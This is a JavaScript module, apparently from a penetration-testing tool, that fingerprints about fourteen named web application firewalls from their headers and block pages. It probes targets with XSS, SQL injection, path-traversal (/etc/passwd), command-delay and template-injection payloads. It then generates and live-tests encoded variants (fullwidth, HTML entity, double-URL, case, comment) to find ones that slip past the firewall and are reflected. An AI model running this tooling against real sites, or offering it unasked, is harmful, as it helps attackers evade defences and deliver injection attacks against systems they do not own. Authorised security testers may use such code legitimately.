/**
 * WAF 指纹与绕过（v2.2）
 *
 * 两件事：
 *   detectWaf   用一组"必拦"载荷探目标，看状态码/响应头/拦截页特征，判断是哪家 WAF
 *   testBypass  对同一参数依次发原始载荷与编码变体，找出"没被拦且回显"的那一个
 *
 * 只做编码/协议层绕过，不做 0day；命中率取决于 WAF 规则新旧与参数上下文。
 */
import { mutatePayload, pathVariants } from './evade.js'
import { normalizeUrl, truncate } from './util.js'

const BLOCK_STATUS = new Set([400, 401, 403, 405, 406, 418, 429, 501, 503])
const BLOCK_BODY = /(access denied|request blocked|blocked by|not acceptable|forbidden|防火墙|拦截|拒绝访问|非法请求|安全狗|云锁|雷池|创宇|发生错误|attention required|cf-error|just a moment)/i

export const WAF_SIGNATURES = [
  {
    id: 'cloudflare',
    name: 'Cloudflare',
    header: /(^|;|\s)(cloudflare|cf-ray|cf-cache-status)|server:\s*cloudflare/i,
    body: /(attention required|cloudflare ray id|cf-error-details|just a moment)/i,
    bypass: ['double-url', 'unicode', 'case', 'comment', 'path'],
  },
  {
    id: 'akamai',
    name: 'Akamai',
    header: /(akamai|akamaighost|x-akamai)/i,
    body: /(reference #\d|akamaighost|access denied)/i,
    bypass: ['case', 'comment', 'double-url'],
  },
  {
    id: 'imperva',
    name: 'Imperva / Incapsula',
    header: /(x-iinfo|visid_incap|incap_ses|incapsula)/i,
    body: /(incapsula|request unsuccessful|_Incapsula_Resource)/i,
    bypass: ['double-url', 'unicode', 'case'],
  },
  {
    id: 'f5',
    name: 'F5 BIG-IP ASM',
    header: /(bigipserver|ts[0-9a-f]{8}|x-wa-info)/i,
    body: /(request rejected|the requested url was rejected|support id)/i,
    bypass: ['case', 'whitespace', 'double-url'],
  },
  {
    id: 'aws-waf',
    name: 'AWS WAF',
    header: /(x-amzn-requestid|x-amzn-errortype)/i,
    body: /(request blocked|aws waf|forbidden)/i,
    bypass: ['case', 'comment', 'unicode'],
  },
  {
    id: 'modsecurity',
    name: 'ModSecurity / CRS',
    header: /(mod_security|modsecurity|naxsi)/i,
    body: /(mod_security|not acceptable|406 not acceptable|naxsi)/i,
    bypass: ['comment', 'case', 'whitespace', 'double-url'],
  },
  {
    id: 'safedog',
    name: '安全狗',
    header: /(safedog)/i,
    body: /(安全狗|safedog)/i,
    bypass: ['unicode', 'double-url', 'comment', 'case'],
  },
  {
    id: 'yunsuo',
    name: '云锁',
    header: /(yunsuo|yunsuolog)/i,
    body: /(云锁|yunsuo)/i,
    bypass: ['unicode', 'case', 'comment'],
  },
  {
    id: 'safeline',
    name: '长亭雷池 / SafeLine',
    header: /(safeline|chaitin)/i,
    body: /(safeline|雷池|chaitin)/i,
    bypass: ['unicode', 'double-url', 'case'],
  },
  {
    id: 'yunaq',
    name: '知道创宇 / 创宇盾',
    header: /(yunaq|knownsec)/i,
    body: /(创宇|yunaq|知道创宇)/i,
    bypass: ['unicode', 'double-url', 'case'],
  },
  {
    id: 'aliyun-waf',
    name: '阿里云 WAF',
    header: /(acw_tc|aliyun_waf)/i,
    body: /(aliyun_waf|errors\.aliyun\.com|阿里云.*(防火墙|安全))/i,
    bypass: ['unicode', 'double-url', 'case'],
  },
  {
    id: 'tencent-waf',
    name: '腾讯云 WAF',
    header: /(qcloud|tencent-waf)/i,
    body: /(腾讯云.*(waf|防火墙)|tencent cloud waf)/i,
    bypass: ['unicode', 'double-url', 'case'],
  },
  {
    id: 'sucuri',
    name: 'Sucuri',
    header: /(x-sucuri|sucuri)/i,
    body: /(sucuri|access denied - sucuri)/i,
    bypass: ['case', 'double-url'],
  },
  {
    id: 'wallarm',
    name: 'Wallarm',
    header: /(wallarm|x-wallarm)/i,
    body: /(wallarm)/i,
    bypass: ['case', 'comment'],
  },
]

export const PROBE_PAYLOADS = [
  '<script>alert(1)</script>',
  "' OR '1'='1",
  '../../../../etc/passwd',
  ';sleep(5)',
  '${7*7}',
  'UNION SELECT 1,2,3',
]

function matchSignature(headers, body) {
  const headerText = Object.entries(headers || {})
    .map(([k, v]) => `${k}: ${Array.isArray(v) ? v.join(';') : v}`)
    .join('\n')
  const hits = []
  for (const sig of WAF_SIGNATURES) {
    let score = 0
    const evidence = []
    if (sig.header && sig.header.test(headerText)) {
      score += 2
      evidence.push('header')
    }
    if (sig.body && sig.body.test(body || '')) {
      score += 2
      evidence.push('body')
    }
    if (score) hits.push({ id: sig.id, name: sig.name, score, evidence, bypass: sig.bypass })
  }
  return hits.sort((a, b) => b.score - a.score || a.id.localeCompare(b.id))
}

function looksBlocked(res) {
  if (!res) return true
  if (BLOCK_STATUS.has(res.status) && res.status !== 401) return true
  return BLOCK_BODY.test(String(res.text || '').slice(0, 4000))
}

/** 探测目标前面有没有 WAF、是哪家。 */
export async function detectWaf({ http, url, payloads = PROBE_PAYLOADS } = {}) {
  const target = normalizeUrl(url)
  if (!target) throw new Error(`非法 url：${url}`)
  let baseline
  try {
    baseline = await http.get(target.href)
  } catch (error) {
    return { ok: false, error: error.message, waf: null }
  }

  const baseHits = matchSignature(baseline.headers, baseline.text)
  const probes = []
  for (const payload of payloads) {
    const probe = new URL(target.href)
    probe.searchParams.set('peel_probe', payload)
    let res
    try {
      res = await http.get(probe.href, { redirect: false })
    } catch (error) {
      probes.push({ payload, error: error.message })
      continue
    }
    probes.push({
      payload,
      status: res.status,
      blocked: looksBlocked(res),
      length: res.length,
      signatures: matchSignature(res.headers, res.text),
    })
  }

  const blockedCount = probes.filter((p) => p.blocked).length
  // 被拦响应里的厂牌比正常页里的"顺手命中"可信：优先取 blocked 响应里分数最高的
  const blockedHits = probes
    .filter((p) => p.blocked && p.signatures?.length)
    .sort((a, b) => (b.signatures[0].score || 0) - (a.signatures[0].score || 0))
  let best = blockedHits[0]?.signatures[0] || baseHits[0] || null

  // 拦截率高但认不出厂牌 → 泛化 WAF
  if (!best && blockedCount >= Math.ceil(probes.length / 2)) {
    best = { id: 'generic', name: 'Unknown WAF / 过滤规则', score: 1, evidence: ['blocked-ratio'], bypass: ['case', 'comment', 'double-url', 'unicode'] }
  }

  return {
    ok: true,
    url: target.href,
    baseline: { status: baseline.status, length: baseline.length, server: baseline.headers.server || '' },
    waf: best,
    blocked: blockedCount,
    total: probes.length,
    probes: probes.map((p) => ({ ...p, signatures: (p.signatures || []).map((s) => s.id) })),
    verdict: best ? `${best.name} (${best.id})` : '未识别到 WAF / 过滤',
  }
}

// ── 绕过 ────────────────────────────────────────────────────────────────
const FULLWIDTH = { '<': '＜', '>': '＞', "'": '’', '"': '”', '(': '（', ')': '）', '=': '＝', '/': '／', '.': '．' }

function fullwidth(payload) {
  return payload.replace(/[<>'"()=/.]/g, (c) => FULLWIDTH[c] || c)
}

function htmlEntity(payload) {
  return payload.replace(/[<>"'()]/g, (c) => `&#${c.charCodeAt(0)};`)
}

const EXTRA = {
  fullwidth: (p) => fullwidth(p),
  'html-entity': (p) => htmlEntity(p),
  'url-single': (p) => encodeURIComponent(p),
}

/**
 * 生成绕过变体（按 WAF 推荐顺序在前）。
 * @returns {{label:string,text:string,hint:string}[]}
 */
export function bypassVariants(payload, waf = null) {
  const encodings = waf?.bypass?.filter((b) => !['path', 'chunked'].includes(b)) || ['case', 'comment', 'double-url']
  const base = mutatePayload(payload, [...new Set([...encodings, 'case', 'comment', 'double-url'])])
  const out = []
  for (const item of base) {
    if (item.label === 'raw') continue
    out.push({ label: item.label, text: item.text, hint: `encoder:${item.label}` })
  }
  for (const [label, fn] of Object.entries(EXTRA)) {
    try {
      const text = fn(payload)
      if (text !== payload && !out.some((o) => o.text === text)) out.push({ label, text, hint: `encoder:${label}` })
    } catch {
      /* ignore */
    }
  }
  // 路径变形只对路径型参数有意义，这里给 path 变体作为 hint
  if (waf?.bypass?.includes('path')) {
    for (const pv of pathVariants('/' + payload.replace(/^\/+/, '')).slice(1, 4)) {
      out.push({ label: `path:${pv.label}`, text: pv.text, hint: 'path-normalization' })
    }
  }
  return out
}

/**
 * 实测绕过：原始载荷应被拦，变体里找"没被拦"的。
 */
export async function testBypass({ http, url, param = 'q', payload = '<script>alert(1)</script>', waf = null, marker = '' } = {}) {
  const target = normalizeUrl(url)
  if (!target) throw new Error(`非法 url：${url}`)
  const send = async (value) => {
    const u = new URL(target.href)
    u.searchParams.set(param, value)
    try {
      const res = await http.get(u.href, { redirect: false })
      return {
        status: res.status,
        blocked: looksBlocked(res),
        reflected: marker ? String(res.text || '').includes(marker) : false,
        length: res.length,
        excerpt: truncate(String(res.text || '').replace(/\s+/g, ' '), 160),
      }
    } catch (error) {
      return { error: error.message, blocked: true }
    }
  }

  const raw = await send(payload)
  const results = []
  for (const variant of bypassVariants(payload, waf)) {
    const res = await send(variant.text)
    const passed = !res.blocked && !res.error && (marker ? res.reflected : res.status < 400)
    results.push({ ...variant, ...res, passed })
  }
  const winners = results.filter((r) => r.passed)
  return {
    ok: winners.length > 0,
    url: target.href,
    param,
    payload,
    waf: waf?.id || 'unknown',
    raw,
    tested: results.length + 1,
    passed: winners.length,
    winners,
    results,
  }
}

export function summarizeWaf(result) {
  const lines = [
    `waf detect  ${result.url}`,
    `verdict     : ${result.verdict}`,
    `blocked     : ${result.blocked}/${result.total}  baseline=${result.baseline.status} ${result.baseline.server}`,
  ]
  for (const p of result.probes.slice(0, 8)) {
    lines.push(`  ${p.status ?? 'ERR'}  blocked=${p.blocked}  ${truncate(p.payload, 40)}${p.signatures?.length ? `  sig=${p.signatures.join(',')}` : ''}`)
  }
  return lines.join('\n')
}